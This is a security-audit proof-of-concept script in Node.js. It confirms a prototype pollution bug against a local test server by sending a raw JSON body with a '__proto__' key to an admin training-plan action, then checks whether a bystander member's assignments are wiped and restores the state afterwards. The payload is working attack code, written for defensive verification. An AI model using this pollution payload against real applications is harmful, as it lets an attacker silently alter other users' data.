/* sec001-confirm.mjs — re-drive prototype pollution with a RAW JSON body (P9 re-verify).
 * The earlier probe sent a JS object literal {__proto__:{...}}, whose __proto__ is dropped by
 * JSON.stringify, so nothing reached the server (a false negative). This sends the wire body as
 * a literal string so `"__proto__"` is a real JSON key that JSON.parse turns into an own property.
 * Read-only against the LOCAL rig only. Restart the rig before running (a warm process stays polluted).
 *   node docs/audit/2026-08-28/scripts/sec001-confirm.mjs > docs/audit/2026-08-28/logs/sec001-confirm-<hhmm>.txt
 */
const SITE = process.env.SITE || "http://127.0.0.1:8888";
function jar() { let c = ""; return { async raw(bodyStr) { const r = await fetch(`${SITE}/api`, { method: "POST", headers: { "Content-Type": "text/plain;charset=utf-8", ...(c ? { cookie: c } : {}) }, body: bodyStr }); const sc = r.headers.get("set-cookie") || ""; const m = /bsi_sess=([^;]*)/.exec(sc); if (m) c = `bsi_sess=${m[1]}`; try { return await r.json(); } catch { return { ok: false }; } },
  call(a, p = {}) { return this.raw(JSON.stringify({ action: a, ...p })); } }; }
async function signIn(s, u, p) { const r = await s.call("login", { username: u, password: p, geo: { country: "US" } }); if (r.ok) { const st = await s.call("noticeState", {}); if (st.outstanding) await s.call("acceptNotice", {}); } return r; }
const su = jar(); if (!(await signIn(su, "director@wisc.edu", "local-demo-1")).ok) { console.log("FATAL: no super — restart ops/dev.mjs --seed"); process.exit(1); }
console.log(`# sec001-confirm — ${SITE}\n`);

/* seed a roster: a member with a plan requirement, plus a bystander who is never targeted */
const roster = [
  ["Email", "Name", "Permission", "Active", "Starting password"],
  ["m1@wisc.edu", "M One", "member", "TRUE", "pp-1"],
  ["m2@wisc.edu", "M Two", "member", "TRUE", "pp-2"],   // the bystander
].map((r) => r.join(",")).join("\n");
await su.call("adminImportPeople", { csv: roster, apply: true, only: ["m1@wisc.edu", "m2@wisc.edu"] });
// ensure both have at least one resolved requirement (compliance is seeded to everyone)
const b1 = (await su.call("trainingPlan", { username: "m1@wisc.edu" })).assigned || [];
const bystanderBefore = (await su.call("trainingPlan", { username: "m2@wisc.edu" })).assigned || [];
console.log(`before: m1 assigned=${b1.length}, bystander m2 assigned=${bystanderBefore.length}`);

/* THE ATTACK: a raw JSON body with a real "__proto__" key. */
const attack = '{"action":"adminSaveTrainingPlan","plan":{"__proto__":{"off":true}}}';
const res = await su.raw(attack);
console.log(`attack adminSaveTrainingPlan {"__proto__":{"off":true}} -> ok:${res.ok}`);

const a1 = (await su.call("trainingPlan", { username: "m1@wisc.edu" })).assigned || [];
const bystanderAfter = (await su.call("trainingPlan", { username: "m2@wisc.edu" })).assigned || [];
console.log(`after:  m1 assigned=${a1.length}, bystander m2 assigned=${bystanderAfter.length}`);

const polluted = bystanderBefore.length > 0 && bystanderAfter.length === 0;
console.log(`\nVERDICT: ${polluted ? "CONFIRMED — Object.prototype.off polluted; a NEVER-TARGETED member's training resolved to 0" : (res.ok ? "not reproduced" : "guarded")}`);

/* restore, so the rig is clean for anything after */
const restore = '{"action":"adminSaveTrainingPlan","plan":{"__proto__":{"off":false}}}';
await su.raw(restore);
const heal = (await su.call("trainingPlan", { username: "m2@wisc.edu" })).assigned || [];
console.log(`restored: bystander m2 assigned=${heal.length} (sent off:false)`);
console.log("\n# note: restart the rig before any further training testing — the warm process was mutated.");
